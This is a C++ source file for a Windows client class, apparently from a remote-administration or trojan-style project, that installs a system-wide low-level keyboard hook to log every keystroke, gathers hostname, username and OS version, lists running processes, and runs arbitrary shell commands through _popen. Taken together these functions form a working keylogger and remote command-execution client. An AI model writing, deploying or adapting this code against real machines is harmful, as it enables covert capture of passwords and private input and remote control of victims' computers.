#ifdef _WIN32

#include "LPTF_Client_Windows.hpp"
#include <windows.h>
#include <tlhelp32.h>
#include <lmcons.h>
#include <string>

static HHOOK       _hook   = nullptr;
static std::string _keylogBuffer = "";

static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        _keylogBuffer += "[" + std::to_string(kb->vkCode) + "]";
    }
    return CallNextHookEx(_hook, nCode, wParam, lParam);
}

LPTF_Client_Windows::LPTF_Client_Windows()
    : _keylogging(false)
{}

LPTF_Client_Windows::LPTF_Client_Windows(const LPTF_Client_Windows& other)
    : _keylogging(other._keylogging)
{}

LPTF_Client_Windows& LPTF_Client_Windows::operator=(const LPTF_Client_Windows& other)
{
    if (this != &other)
        _keylogging = other._keylogging;
    return *this;
}

LPTF_Client_Windows::~LPTF_Client_Windows()
{
    if (_keylogging)
        stopKeylog();
}

std::string LPTF_Client_Windows::getSysInfo()
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname));

    char username[UNLEN + 1];
    DWORD len = UNLEN + 1;
    GetUserNameA(username, &len);

    OSVERSIONINFOA osInfo;
    osInfo.dwOSVersionInfoSize = sizeof(osInfo);
    GetVersionExA(&osInfo);

    return "Hostname : " + std::string(hostname) + "\n"
         + "Username : " + std::string(username) + "\n"
         + "OS       : Windows "
         + std::to_string(osInfo.dwMajorVersion) + "."
         + std::to_string(osInfo.dwMinorVersion);
}

std::string LPTF_Client_Windows::getProcessList()
{
    std::string result;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return "Erreur snapshot";

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    if (Process32First(snapshot, &pe)) {
        do {
            result += std::to_string(pe.th32ProcessID)
                   + " - " + pe.szExeFile + "\n";
        } while (Process32Next(snapshot, &pe));
    }
    CloseHandle(snapshot);
    return result;
}

std::string LPTF_Client_Windows::execCommand(const std::string& cmd)
{
    std::string result;
    char        buffer[256];
    FILE*       pipe = _popen(cmd.c_str(), "r");
    if (!pipe)
        return "Erreur execution";
    while (fgets(buffer, sizeof(buffer), pipe))
        result += buffer;
    _pclose(pipe);
    return result;
}

void LPTF_Client_Windows::startKeylog()
{
    _keylogging   = true;
    _keylogBuffer = "";
    _hook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
}

void LPTF_Client_Windows::stopKeylog()
{
    _keylogging = false;
    if (_hook) {
        UnhookWindowsHookEx(_hook);
        _hook = nullptr;
    }
}

std::string LPTF_Client_Windows::getKeylogBuffer()
{
    std::string tmp = _keylogBuffer;
    _keylogBuffer   = "";
    return tmp;
}

bool LPTF_Client_Windows::isKeylogging() const
{
    return _keylogging;
}

#endif // _WIN32